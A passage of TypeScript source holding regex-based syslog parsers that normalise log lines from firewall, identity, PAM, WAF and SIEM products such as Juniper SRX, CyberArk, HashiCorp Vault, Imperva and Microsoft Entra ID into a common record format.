// AUTO-SPLIT (mechanical) from server/logParsers.ts (pack13-juniper-fortinac-varonis-proofpoint-tap-mime).
// Parser bodies are byte-verbatim; only `export` was added. Dispatch ORDER is
// defined solely by server/logParsers.ts — adding a parser here does nothing
// until the barrel's dispatch chain calls it.
import { _kvqLoose, NormalizedLog, _extractIOCsFromMessage, _isJsonDoc, _kvq, extractIPs, extractTimestamp, mapSeverity, safeIp, safePort, safeProto, safeUser, _isIdsAlertLine, vendorTime } from "./common";
import { WIN_EVENT_MAP } from "./pack01-cef";
import { cefDeviceTime } from "./cefLeefTime";


// ── Batch 52 — Juniper, FortiNAC, Varonis, Proofpoint TAP, Mimecast, Exabeam ───────────────────

// Juniper SRX / EX firewall syslog (JunOS)
//   juniper: FIREWALL_DENY src_ip=1.2.3.4 dst_ip=5.6.7.8 src_port=54321 dst_port=443 proto=TCP zone=untrust policy=deny-all
export function parseJuniperSRXSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:juniper|JunOS|juniper.*srx|juniper.*ex|juniper.*qfx)\b/i.test(line)) return null;
  if (!/\b(?:FIREWALL_|RT_FLOW|zone=|policy=)\b/i.test(line)) return null;
  const ts = extractTimestamp(line);
  const srcIp = /src_ip=([\d.a-f:]+)/i.exec(line)?.[1] ?? "";
  const dstIp = /dst_ip=([\d.a-f:]+)/i.exec(line)?.[1] ?? "";
  const dstPort = /dst_port=(\d+)/i.exec(line)?.[1] ?? "";
  const proto = /proto=(\w+)/i.exec(line)?.[1] ?? "";
  const zone = /zone=(\S+)/i.exec(line)?.[1] ?? "";
  const policy = _kvq(line, "policy") ?? "";
  const action = /FIREWALL_(\w+)/i.exec(line)?.[1] ?? /action=(\w+)/i.exec(line)?.[1] ?? "";
  const lvl = /DENY|DROP|REJECT/i.test(action) ? "warn" : "info";
  return {
    timestamp: ts ?? new Date(),
    source: "juniper-srx",
    level: lvl,
    category: "network",
    message: `Juniper ${action} ${proto} ${srcIp}→${dstIp}:${dstPort} zone=${zone} policy=${policy}`,
    sourceIp: safeIp(srcIp),
    destinationIp: safeIp(dstIp),
    port: safePort(dstPort ? parseInt(dstPort, 10) : undefined),
    protocol: safeProto(proto),
    action,
    rawLine: line,
    parserUsed: "parseJuniperSRXSyslog",
  };
}

// Fortinet FortiNAC syslog
//   fortinac: user=alice mac=aa:bb:cc:dd:ee:ff ip=10.1.2.3 vlan=100 policy=Corp action=PERMIT event=UserAuth
export function parseFortiNACSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:fortinac|fortiNAC|FortiNAC)\b/i.test(line)) return null;
  if (!/\b(?:mac=|vlan=|policy=|event=)\b/i.test(line)) return null;
  const ts = extractTimestamp(line);
  const user = /user=(\S+)/i.exec(line)?.[1] ?? "";
  const mac = /mac=([\da-f:]+)/i.exec(line)?.[1] ?? "";
  const ip = /ip=([\d.a-f:]+)/i.exec(line)?.[1] ?? "";
  const vlan = /vlan=(\d+)/i.exec(line)?.[1] ?? "";
  const policy = _kvq(line, "policy") ?? "";
  const action = /action=(\w+)/i.exec(line)?.[1] ?? "";
  const event = /event=(\S+)/i.exec(line)?.[1] ?? "";
  const lvl = /DENY|QUARANTINE|ISOLATE/i.test(action) ? "warn" : "info";
  return {
    timestamp: ts ?? new Date(),
    source: "fortinet-nac",
    level: lvl,
    category: "authentication",
    message: `FortiNAC ${event} ${action} user=${user} mac=${mac} ip=${ip} vlan=${vlan} policy=${policy}`,
    user: safeUser(user),
    sourceIp: safeIp(ip),
    action,
    rawLine: line,
    parserUsed: "parseFortiNACSyslog",
  };
}

// ── Batch 51 — Okta Identity, Ping Identity, SailPoint IIQ, CyberArk PAM, Delinea ─────────────

// Okta Workforce Identity syslog (system log)
//   okta: actor=alice@corp.com event_type=user.session.start outcome=SUCCESS target=VPN app=Okta ip=1.2.3.4 geo=US
export function parseOktaWorkforceSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:okta|okta.*identity)\b/i.test(line)) return null;
  if (!/\b(?:event_type=|outcome=|actor=)\b/i.test(line)) return null;
  const ts = extractTimestamp(line);
  const actor = /actor=(\S+)/i.exec(line)?.[1] ?? "";
  const eventType = /event_type=([^\s,]+)/i.exec(line)?.[1] ?? "";
  const outcome = /outcome=(\w+)/i.exec(line)?.[1] ?? "";
  const target = /target=([^\s,]+)/i.exec(line)?.[1] ?? "";
  const ip = /ip=([\d.a-f:]+)/i.exec(line)?.[1] ?? "";
  const geo = /geo=(\w{2})/i.exec(line)?.[1] ?? "";
  const lvl = /FAILURE|DENIED|LOCKED/i.test(outcome) ? "warn" : "info";
  return {
    timestamp: ts ?? new Date(),
    source: "okta-workforce",
    level: lvl,
    category: "authentication",
    message: `Okta ${eventType} outcome=${outcome} actor=${actor} target=${target} ip=${ip} geo=${geo}`,
    user: safeUser(actor),
    sourceIp: safeIp(ip),
    action: eventType,
    rawLine: line,
    parserUsed: "parseOktaWorkforceSyslog",
  };
}

// Ping Identity / PingFederate syslog
//   pingfed: event=OAuthAuthzCode client_id=myapp user=bob@corp.com result=success grant_type=code ip=1.2.3.4
export function parsePingIdentitySyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:pingfederate|pingidentity|ping.*federation|PingFed)\b/i.test(line)) return null;
  if (!/\b(?:client_id=|grant_type=|event=)\b/i.test(line)) return null;
  const ts = extractTimestamp(line);
  const event = /event=([^\s,]+)/i.exec(line)?.[1] ?? "";
  const clientId = /client_id=(\S+)/i.exec(line)?.[1] ?? "";
  const user = /user=(\S+)/i.exec(line)?.[1] ?? "";
  const result = /result=(\w+)/i.exec(line)?.[1] ?? "";
  const grantType = /grant_type=(\S+)/i.exec(line)?.[1] ?? "";
  const ip = /ip=([\d.a-f:]+)/i.exec(line)?.[1] ?? "";
  const lvl = /fail|deny|error/i.test(result) ? "warn" : "info";
  return {
    timestamp: ts ?? new Date(),
    source: "ping-identity",
    level: lvl,
    category: "authentication",
    message: [`PingFed ${event}`.trim(),
              clientId ? `client=${clientId}` : "",
              user ? `user=${user}` : "",
              result ? `result=${result}` : "",
              grantType ? `grant=${grantType}` : "",
              ip ? `ip=${ip}` : ""].filter(Boolean).join(" "),
    user: safeUser(user),
    sourceIp: safeIp(ip),
    action: event,
    rawLine: line,
    parserUsed: "parsePingIdentitySyslog",
  };
}

// SailPoint IdentityIQ (IIQ) syslog
//   sailpoint: task=AccessRequest identity=bob.smith entitlement=FinanceRead approver=alice action=approved policy=SoD
export function parseSailPointIIQSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:sailpoint|identityiq|IIQ\b)\b/i.test(line)) return null;
  if (!/\b(?:identity=|entitlement=|task=|policy=)\b/i.test(line)) return null;
  const ts = extractTimestamp(line);
  const task = /task=([^\s,]+)/i.exec(line)?.[1] ?? "";
  const identity = /identity=([^\s,]+)/i.exec(line)?.[1] ?? "";
  const entitlement = /entitlement=([^\s,]+)/i.exec(line)?.[1] ?? "";
  const approver = /approver=(\S+)/i.exec(line)?.[1] ?? "";
  const action = /action=(\w+)/i.exec(line)?.[1] ?? "";
  const policy = _kvq(line, "policy") ?? "";
  const lvl = /rejected|revoke|violation/i.test(action + task) ? "warn" : "info";
  return {
    timestamp: ts ?? new Date(),
    source: "sailpoint-iiq",
    level: lvl,
    category: "identity",
    message: `SailPoint ${task} identity=${identity} entitlement=${entitlement} approver=${approver} action=${action} policy=${policy}`,
    user: safeUser(identity),
    action,
    rawLine: line,
    parserUsed: "parseSailPointIIQSyslog",
  };
}

// CyberArk PAM syslog
//   cyberark: vault=ProdVault safe=Finance account=svc-oracle user=alice session_id=S123 activity=Retrieve action=success
export function parseCyberArkSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:cyberark|CyberArk|EPM\b)\b/i.test(line)) return null;
  if (!/\b(?:vault=|safe=|account=|session_id=)\b/i.test(line)) return null;
  // This parser is for the lower-case `vault=/safe=/account=/session_id=`
  // dialect. Its `safe=` test matches the EPV form's `Safe=` too, so it
  // claimed those records — and parseCyberArkPAS, which reads the activity,
  // the target account and the result, sits after it. Defer on that
  // vocabulary. Kept in step with the dispatch pre-filter.
  if (/\bSafe=/.test(line) && /\b(?:Activity|Requester)=/i.test(line)) return null;
  const ts = extractTimestamp(line);
  const vault = /vault=(\S+)/i.exec(line)?.[1] ?? "";
  const safe = /safe=(\S+)/i.exec(line)?.[1] ?? "";
  const account = /account=(\S+)/i.exec(line)?.[1] ?? "";
  const user = /user=(\S+)/i.exec(line)?.[1] ?? "";
  const sessionId = /session_id=(\S+)/i.exec(line)?.[1] ?? "";
  // A quoted activity — `activity="Retrieve password"` — was captured by a
  // pattern that stops at the first space, yielding the fragment `"Retrieve`:
  // a two-word operation silently truncated at its first word, with a stray
  // quote attached.
  const activity = /activity="([^"]+)"/i.exec(line)?.[1]
    ?? /activity=([^\s,]+)/i.exec(line)?.[1] ?? "";
  const action = /action=(\w+)/i.exec(line)?.[1] ?? "";
  const lvl = /fail|deny|error|illegal/i.test(action + activity) ? "warn" : "info";
  return {
    timestamp: ts ?? new Date(),
    source: "cyberark-pam",
    level: lvl,
    category: "identity",
    // Every field was printed whether or not it had a value, so a record with
    // no session and no verdict ended `user= session= action=` — empty
    // assignments that read as "this field is blank" rather than "the record
    // did not state it", and that match as literals for anything scanning the
    // message.
    message: ["CyberArk", activity,
              vault ? `vault=${vault}` : "",
              safe ? `safe=${safe}` : "",
              account ? `account=${account}` : "",
              user ? `user=${user}` : "",
              sessionId ? `session=${sessionId}` : "",
              action ? `action=${action}` : ""].filter(Boolean).join(" "),
    user: safeUser(user),
    // `?? ""` put an EMPTY STRING in the verdict column rather than leaving it
    // unset — a value that is not a verdict and not an absence.
    action: action || undefined,
    fields: {
      ...(activity ? { operation: activity.slice(0, 96) } : {}),
      ...(safe ? { policyName: safe.slice(0, 64) } : {}),
      ...(account ? { targetUser: account.slice(0, 64) } : {}),
      ...(sessionId ? { sessionId: sessionId.slice(0, 64) } : {}),
    },
    rawLine: line,
    parserUsed: "parseCyberArkSyslog",
  };
}

// Delinea (Thycotic) Secret Server syslog
//   delinea: user=alice event=SecretView secret_id=42 secret_name=ProdDB folder=Servers ip=10.1.2.3 result=success
export function parseDelineaSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:delinea|thycotic|secret.*server|SecretServer)\b/i.test(line)) return null;
  if (!/\b(?:secret_id=|secret_name=|event=)\b/i.test(line)) return null;
  const ts = extractTimestamp(line);
  const event = /event=([^\s,]+)/i.exec(line)?.[1] ?? "";
  const user = /user=(\S+)/i.exec(line)?.[1] ?? "";
  const secretId = /secret_id=(\d+)/i.exec(line)?.[1] ?? "";
  const secretName = /secret_name=([^\s,]+)/i.exec(line)?.[1] ?? "";
  const folder = /folder=([^\s,]+)/i.exec(line)?.[1] ?? "";
  const ip = /ip=([\d.a-f:]+)/i.exec(line)?.[1] ?? "";
  const result = /result=(\w+)/i.exec(line)?.[1] ?? "";
  const lvl = /fail|deny/i.test(result) ? "warn" : /delete|disable|checkout.*force/i.test(event) ? "warn" : "info";
  return {
    timestamp: ts ?? new Date(),
    source: "delinea-secret-server",
    level: lvl,
    category: "identity",
    message: `Delinea ${event} user=${user} secret=${secretId}:${secretName} folder=${folder} ip=${ip} result=${result}`,
    user: safeUser(user),
    sourceIp: safeIp(ip),
    action: event,
    rawLine: line,
    parserUsed: "parseDelineaSyslog",
  };
}

// ── Batch 50 — HashiCorp Vault, Kubernetes Audit, Prisma Cloud, F5 BIG-IP, Cisco Duo ──────────

// HashiCorp Vault audit syslog
//   vault: path=secret/data/prod op=read client_token=s.abc123 remote_addr=10.1.2.3 user=app-service auth_type=token
export function parseHashiCorpVaultSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:vault|hashicorp.*vault)\b/i.test(line)) return null;
  if (!/\b(?:path=|op=|client_token=|auth_type=)\b/i.test(line)) return null;
  const ts = extractTimestamp(line);
  const path = _kvq(line, "path") ?? "";
  const op = /op=(\w+)/i.exec(line)?.[1] ?? "";
  const user = /user=(\S+)/i.exec(line)?.[1] ?? "";
  const srcIp = /remote_addr=([\d.a-f:]+)/i.exec(line)?.[1] ?? "";
  const authType = /auth_type=(\S+)/i.exec(line)?.[1] ?? "";
  const error = /error=([^\s,]+)/i.exec(line)?.[1] ?? "";
  const lvl = error ? "warn" : /delete|revoke|unseal/i.test(op) ? "warn" : "info";
  return {
    timestamp: ts ?? new Date(),
    source: "hashicorp-vault",
    level: lvl,
    category: "identity",
    message: `Vault ${op} path=${path} user=${user} auth=${authType} src=${srcIp}${error ? ` error=${error}` : ""}`,
    user: safeUser(user),
    sourceIp: safeIp(srcIp),
    action: op,
    rawLine: line,
    parserUsed: "parseHashiCorpVaultSyslog",
  };
}

// Prisma Cloud (CSPM/CWPP) syslog
//   prisma: policy_name=S3BucketPublic severity=high resource_id=arn:aws:s3:::my-bucket account_id=123456 status=open
export function parsePrismaCloudSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:prisma.*cloud|palo.*prisma|twistlock)\b/i.test(line)) return null;
  if (!/\b(?:policy_name=|resource_id=|account_id=)\b/i.test(line)) return null;
  const ts = extractTimestamp(line);
  const policy = _kvq(line, "policy_name") ?? "";
  const severity = /severity=(\w+)/i.exec(line)?.[1] ?? "medium";
  const resourceId = /resource_id=([^\s,]+)/i.exec(line)?.[1] ?? "";
  const accountId = /account_id=(\S+)/i.exec(line)?.[1] ?? "";
  const status = /status=(\w+)/i.exec(line)?.[1] ?? "";
  const lvl = /high|critical/i.test(severity) ? "error" : /medium/i.test(severity) ? "warn" : "info";
  return {
    timestamp: ts ?? new Date(),
    source: "prisma-cloud",
    level: lvl,
    category: "vulnerability",
    message: `Prisma Cloud ${policy} severity=${severity} resource=${resourceId} account=${accountId} status=${status}`,
    action: policy,
    rawLine: line,
    parserUsed: "parsePrismaCloudSyslog",
  };
}

// F5 BIG-IP ASM / LTM syslog
//   bigip: unit_hostname=bigip01 attack_type=SQL+Injection severity=critical src_ip=1.2.3.4 uri=/login support_id=12345
export function parseF5BIGIPSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:bigip|f5.*bigip|BIG-IP|ltm\b|asm\b)\b/i.test(line)) return null;
  if (!/\b(?:unit_hostname=|attack_type=|support_id=|virtual_server=)\b/i.test(line)) return null;
  const ts = extractTimestamp(line);
  const hostname = /unit_hostname=(\S+)/i.exec(line)?.[1] ?? "";
  const attackType = /attack_type=([^\s,]+)/i.exec(line)?.[1] ?? "";
  const severity = /severity=(\w+)/i.exec(line)?.[1] ?? "medium";
  const srcIp = /src_ip=([\d.a-f:]+)/i.exec(line)?.[1] ?? "";
  const uri = _kvq(line, "uri") ?? "";
  const action = /action=(\w+)/i.exec(line)?.[1] ?? "block";
  const lvl = /critical|high/i.test(severity) ? "error" : /medium/i.test(severity) ? "warn" : "info";
  return {
    timestamp: ts ?? new Date(),
    source: "f5-bigip",
    level: lvl,
    category: "network",
    message: `F5 BIG-IP ${attackType} ${action} src=${srcIp} uri=${String(uri).slice(0, 60)} severity=${severity} host=${hostname}`,
    sourceIp: safeIp(srcIp),
    hostname,
    action,
    rawLine: line,
    parserUsed: "parseF5BIGIPSyslog",
  };
}

// Cisco Duo MFA syslog
//   duo: user=alice@corp.com result=SUCCESS factor=Duo+Push application=VPN ip=1.2.3.4 reason=user_approved integration=Palo
export function parseCiscoDuoSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:duo|cisco.*duo|Duo.*Security)\b/i.test(line)) return null;
  if (!/\b(?:result=|factor=|integration=|reason=)\b/i.test(line)) return null;
  const ts = extractTimestamp(line);
  const user = /user=(\S+)/i.exec(line)?.[1] ?? "";
  const result = /result=(\w+)/i.exec(line)?.[1] ?? "";
  const factor = /factor=([^\s,]+)/i.exec(line)?.[1] ?? "";
  const application = /application=([^\s,]+)/i.exec(line)?.[1] ?? "";
  const ip = /ip=([\d.a-f:]+)/i.exec(line)?.[1] ?? "";
  const reason = /reason=([^\s,]+)/i.exec(line)?.[1] ?? "";
  const lvl = /FAILURE|FRAUD|DENY/i.test(result) ? "warn" : "info";
  return {
    timestamp: ts ?? new Date(),
    source: "cisco-duo",
    level: lvl,
    category: "authentication",
    message: `Duo MFA ${result} user=${user} factor=${factor} app=${application} ip=${ip} reason=${reason}`,
    user: safeUser(user),
    sourceIp: safeIp(ip),
    action: result,
    rawLine: line,
    parserUsed: "parseCiscoDuoSyslog",
  };
}

// Lacework CSPM/CWPP syslog
//   lacework: alert_id=LW-123 severity=high policy=LW_Policy_1 resource=i-abc123 account=123456 category=AWS_Config
export function parseLaceworkSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\blacework\b/i.test(line)) return null;
  if (!/\b(?:alert_id=|policy=|resource=)\b/i.test(line)) return null;
  const ts = extractTimestamp(line);
  const alertId = /alert_id=(\S+)/i.exec(line)?.[1] ?? "";
  const severity = /severity=(\w+)/i.exec(line)?.[1] ?? "medium";
  const policy = _kvq(line, "policy") ?? "";
  const resource = _kvq(line, "resource") ?? "";
  const account = /account=(\S+)/i.exec(line)?.[1] ?? "";
  const category = /category=([^\s,]+)/i.exec(line)?.[1] ?? "";
  const lvl = /high|critical/i.test(severity) ? "error" : /medium/i.test(severity) ? "warn" : "info";
  return {
    timestamp: ts ?? new Date(),
    source: "lacework",
    level: lvl,
    category: "vulnerability",
    message: `Lacework ${alertId} policy=${policy} severity=${severity} resource=${resource} account=${account} category=${category}`,
    action: policy || alertId,
    rawLine: line,
    parserUsed: "parseLaceworkSyslog",
  };
}

// ── Batch 49 — Elastic Security, Splunk SIEM, QRadar, LogRhythm, Imperva, Aruba ─────────────

// Elastic Security detection rule alert syslog
//   elastic-security: rule_name=LateralMovement severity=high alert_id=ELK-001 host=SERVER01 user=admin mitre=T1570
export function parseElasticSecuritySyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:elastic.*security|elastic.*siem|kibana.*alert|elasticsearch.*alert)\b/i.test(line)) return null;
  if (!/\b(?:rule_name=|alert_id=|mitre=|host=)\b/i.test(line)) return null;
  const ts = extractTimestamp(line);
  const ruleName = _kvq(line, "rule_name") ?? "";
  const severity = /severity=(\w+)/i.exec(line)?.[1] ?? "medium";
  const host = /host=(\S+)/i.exec(line)?.[1] ?? "";
  const user = /user=(\S+)/i.exec(line)?.[1] ?? "";
  const mitre = /mitre=([^\s,]+)/i.exec(line)?.[1] ?? "";
  const alertId = /alert_id=(\S+)/i.exec(line)?.[1] ?? "";
  const lvl = /high|critical/i.test(severity) ? "error" : /medium/i.test(severity) ? "warn" : "info";
  return {
    timestamp: ts ?? new Date(),
    source: "elastic-security",
    level: lvl,
    category: "threat",
    message: [`Elastic Security ${ruleName}`.trim(),
              severity ? `severity=${severity}` : "", host ? `host=${host}` : "",
              user ? `user=${user}` : "", mitre ? `mitre=${mitre}` : ""].filter(Boolean).join(" "),
    user: safeUser(user),
    hostname: host,
    action: ruleName || alertId,
    rawLine: line,
    parserUsed: "parseElasticSecuritySyslog",
  };
}

// Splunk SIEM notable event syslog
//   splunk: search_name=BruteForce rule_id=SPL-1234 severity=high src_ip=1.2.3.4 dest_ip=5.6.7.8 user=admin count=50
export function parseSplunkNotableSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:splunk|splunkd|splunk.*notable)\b/i.test(line)) return null;
  if (!/\b(?:search_name=|rule_id=|notable|risk_score=)\b/i.test(line)) return null;
  const ts = extractTimestamp(line);
  const searchName = /search_name=([^\s,]+)/i.exec(line)?.[1] ?? "";
  const ruleId = /rule_id=(\S+)/i.exec(line)?.[1] ?? "";
  const severity = /severity=(\w+)/i.exec(line)?.[1] ?? "medium";
  const srcIp = /src_ip=([\d.a-f:]+)/i.exec(line)?.[1] ?? "";
  const dstIp = /dest_ip=([\d.a-f:]+)/i.exec(line)?.[1] ?? "";
  const user = /user=(\S+)/i.exec(line)?.[1] ?? "";
  const count = /count=(\d+)/i.exec(line)?.[1] ?? "";
  const lvl = /high|critical/i.test(severity) ? "error" : /medium/i.test(severity) ? "warn" : "info";
  return {
    timestamp: ts ?? new Date(),
    source: "splunk-siem",
    level: lvl,
    category: "threat",
    message: `Splunk notable ${searchName} rule=${ruleId} severity=${severity} src=${srcIp} dst=${dstIp} user=${user} count=${count}`,
    user: safeUser(user),
    sourceIp: safeIp(srcIp),
    destinationIp: safeIp(dstIp),
    action: searchName || ruleId,
    rawLine: line,
    parserUsed: "parseSplunkNotableSyslog",
  };
}

// Imperva WAF / DDoS Protection syslog
//   imperva: attack_type=SQLi src_ip=1.2.3.4 url=/login action=blocked severity=critical country=CN
export function parseImpervaSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:imperva|incapsula|Distil)\b/i.test(line)) return null;
  if (!/\b(?:attack_type=|action=blocked|action=allow|url=)\b/i.test(line)) return null;
  const ts = extractTimestamp(line);
  const attackType = /attack_type=([^\s,]+)/i.exec(line)?.[1] ?? "";
  const srcIp = /src_ip=([\d.a-f:]+)/i.exec(line)?.[1] ?? "";
  const url = _kvq(line, "url") ?? "";
  const action = /action=(\w+)/i.exec(line)?.[1] ?? "";
  const severity = /severity=(\w+)/i.exec(line)?.[1] ?? "medium";
  const country = /country=(\w{2})/i.exec(line)?.[1] ?? "";
  const lvl = /critical|high/i.test(severity) || /SQLi|XSS|RCE|LFI/i.test(attackType) ? "error" : "warn";
  return {
    timestamp: ts ?? new Date(),
    source: "imperva-waf",
    level: lvl,
    category: "network",
    message: `Imperva ${attackType} ${action} src=${srcIp} country=${country} url=${String(url).slice(0, 60)}`,
    sourceIp: safeIp(srcIp),
    action,
    rawLine: line,
    parserUsed: "parseImpervaSyslog",
  };
}

// Aruba ClearPass Network Access Control syslog
//   aruba: user=alice mac=aa:bb:cc:dd:ee:ff role=Employee vlan=100 policy=CorpAccess auth_method=802.1X result=Allow
export function parseArubaClearPassSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:aruba|clearpass|ClearPass)\b/i.test(line)) return null;
  if (!/\b(?:mac=|role=|auth_method=|policy=)\b/i.test(line)) return null;
  const ts = extractTimestamp(line);
  const user = /user=(\S+)/i.exec(line)?.[1] ?? "";
  const mac = /mac=([\da-f:]+)/i.exec(line)?.[1] ?? "";
  const role = /role=(\S+)/i.exec(line)?.[1] ?? "";
  const policy = _kvq(line, "policy") ?? "";
  const authMethod = /auth_method=(\S+)/i.exec(line)?.[1] ?? "";
  const result = /result=(\w+)/i.exec(line)?.[1] ?? "";
  const srcIp = /ip=([\d.a-f:]+)/i.exec(line)?.[1] ?? "";
  const lvl = /Deny|Reject|Fail/i.test(result) ? "warn" : "info";
  return {
    timestamp: ts ?? new Date(),
    source: "aruba-clearpass",
    level: lvl,
    category: "authentication",
    message: `ClearPass ${result} user=${user} mac=${mac} role=${role} policy=${policy} auth=${authMethod}`,
    user: safeUser(user),
    sourceIp: safeIp(srcIp),
    action: result,
    rawLine: line,
    parserUsed: "parseArubaClearPassSyslog",
  };
}

// ── Batch 48 — Microsoft Sentinel, Azure Firewall, Defender for Identity, Entra ID, Netskope ──

// Microsoft Sentinel analytics rule alert syslog
//   sentinel: rule_name=SuspiciousLogin severity=High alert_id=ALT-001 workspace=ws-prod tactics=InitialAccess
export function parseMSSentinelSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:microsoft.*sentinel|azure.*sentinel|sentinel.*alert)\b/i.test(line)) return null;
  if (!/\b(?:rule_name=|alert_id=|workspace=)\b/i.test(line)) return null;
  const ts = extractTimestamp(line);
  const ruleName = _kvq(line, "rule_name") ?? "";
  const severity = /severity=(\w+)/i.exec(line)?.[1] ?? "medium";
  const alertId = /alert_id=(\S+)/i.exec(line)?.[1] ?? "";
  const tactics = /tactics=([^\s,]+)/i.exec(line)?.[1] ?? "";
  const workspace = /workspace=(\S+)/i.exec(line)?.[1] ?? "";
  const lvl = /High|Critical/i.test(severity) ? "error" : /Medium/i.test(severity) ? "warn" : "info";
  return {
    timestamp: ts ?? new Date(),
    source: "microsoft-sentinel",
    level: lvl,
    category: "threat",
    message: `Sentinel alert ${alertId} rule=${ruleName} severity=${severity} tactics=${tactics} workspace=${workspace}`,
    action: ruleName || alertId,
    rawLine: line,
    parserUsed: "parseMSSentinelSyslog",
  };
}

// Azure Firewall threat intelligence / network rule syslog
//   azfw: rule_collection=CoreNetworkRules rule=BlockMalware action=Deny src_ip=1.2.3.4 dst_ip=5.6.7.8 protocol=TCP port=443
export function parseAzureFirewallSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:azure.*firewall|azfw|AzureFirewall)\b/i.test(line)) return null;
  if (!/\b(?:rule_collection=|rule=|action=Deny|action=Allow)\b/i.test(line)) return null;
  const ts = extractTimestamp(line);
  const rule = _kvq(line, "rule") ?? "";
  const ruleCollection = _kvq(line, "rule_collection") ?? "";
  const action = /action=(\w+)/i.exec(line)?.[1] ?? "";
  const srcIp = /src_ip=([\d.a-f:]+)/i.exec(line)?.[1] ?? "";
  const dstIp = /dst_ip=([\d.a-f:]+)/i.exec(line)?.[1] ?? "";
  const port = /port=(\d+)/i.exec(line)?.[1] ?? "";
  const protocol = /protocol=(\w+)/i.exec(line)?.[1] ?? "";
  const lvl = /Deny|Drop|Block/i.test(action) ? "warn" : "info";
  return {
    timestamp: ts ?? new Date(),
    source: "azure-firewall",
    level: lvl,
    category: "network",
    // Same template, same defect as the JSON sibling: interpolated
    // unconditionally, so a record without a rule or collection rendered bare
    // `rule=` and `collection=`.
    message: [`AzFW ${action}`.trim(), protocol,
              srcIp && dstIp ? `${srcIp}→${dstIp}${port ? `:${port}` : ""}` : "",
              rule ? `rule=${rule}` : "",
              ruleCollection ? `collection=${ruleCollection}` : ""].filter(Boolean).join(" "),
    sourceIp: safeIp(srcIp),
    destinationIp: safeIp(dstIp),
    port: safePort(port ? parseInt(port, 10) : undefined),
    protocol: safeProto(protocol),
    action,
    rawLine: line,
    parserUsed: "parseAzureFirewallSyslog",
  };
}

// Microsoft Defender for Identity (MDI) alert syslog
//   mdi: alert_name=PassTheHash domain=corp.com targeted_user=alice severity=High dc=DC01 evidence=LateralMovement
export function parseMDISyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:defender.*identity|MDI\b|azure.*atp|AzureATP)\b/i.test(line)) return null;
  if (!/\b(?:alert_name=|targeted_user=|dc=)\b/i.test(line)) return null;
  const ts = extractTimestamp(line);
  const alertName = /alert_name=([^\s,]+)/i.exec(line)?.[1] ?? "";
  const domain = /domain=(\S+)/i.exec(line)?.[1] ?? "";
  const targetUser = /targeted_user=(\S+)/i.exec(line)?.[1] ?? "";
  const severity = /severity=(\w+)/i.exec(line)?.[1] ?? "medium";
  const dc = /dc=(\S+)/i.exec(line)?.[1] ?? "";
  const evidence = /evidence=(\S+)/i.exec(line)?.[1] ?? "";
  const lvl = /High|Critical/i.test(severity) ? "error" : "warn";
  return {
    timestamp: ts ?? new Date(),
    source: "microsoft-defender-identity",
    level: lvl,
    category: "threat",
    message: `MDI ${alertName} domain=${domain} user=${targetUser} dc=${dc} evidence=${evidence}`,
    user: safeUser(targetUser),
    hostname: dc,
    action: alertName,
    rawLine: line,
    parserUsed: "parseMDISyslog",
  };
}

// Microsoft Entra ID (formerly Azure AD) sign-in syslog
//   entra: user=alice@corp.com ip=1.2.3.4 status=Failure reason=InvalidPassword app=Office365 ca_policy=RequireMFA country=RU
export function parseMSEntraIDSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:entra.*id|microsoft.*entra|azure.*active.*directory|AAD\b)\b/i.test(line)) return null;
  if (!/\b(?:ca_policy=|status=Failure|status=Success|reason=)\b/i.test(line)) return null;
  const ts = extractTimestamp(line);
  const user = /user=(\S+)/i.exec(line)?.[1] ?? "";
  const ip = /ip=([\d.a-f:]+)/i.exec(line)?.[1] ?? "";
  const status = /status=(\w+)/i.exec(line)?.[1] ?? "";
  const reason = /reason=([^\s,]+)/i.exec(line)?.[1] ?? "";
  const app = /app=([^\s,]+)/i.exec(line)?.[1] ?? "";
  const country = /country=(\w{2})/i.exec(line)?.[1] ?? "";
  const caPolicy = /ca_policy=([^\s,]+)/i.exec(line)?.[1] ?? "";
  const lvl = /Failure|Block/i.test(status) ? "warn" : "info";
  return {
    timestamp: ts ?? new Date(),
    source: "microsoft-entra-id",
    level: lvl,
    category: "authentication",
    message: `Entra sign-in ${status} user=${user} ip=${ip} country=${country} app=${app} reason=${reason} ca=${caPolicy}`,
    user: safeUser(user),
    sourceIp: safeIp(ip),
    action: status,
    rawLine: line,
    parserUsed: "parseMSEntraIDSyslog",
  };
}

// Netskope CASB / SSE syslog

// ── Batch 47 — Microsoft Intune/MDM, Defender for Cloud, SentinelOne Ranger, Sophos, Tanium ───

// Microsoft Intune — device compliance & MDM enrollment syslog
//   intune: device_id=DEV123 user=alice@corp.com compliance=NonCompliant policy=RequireBitLocker action=block
export function parseMSIntuneSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:intune|mdm.*microsoft|microsoft.*mdm)\b/i.test(line)) return null;
  if (!/\b(?:device_id=|compliance=|enrollment=|policy=)\b/i.test(line)) return null;
  const ts = extractTimestamp(line);
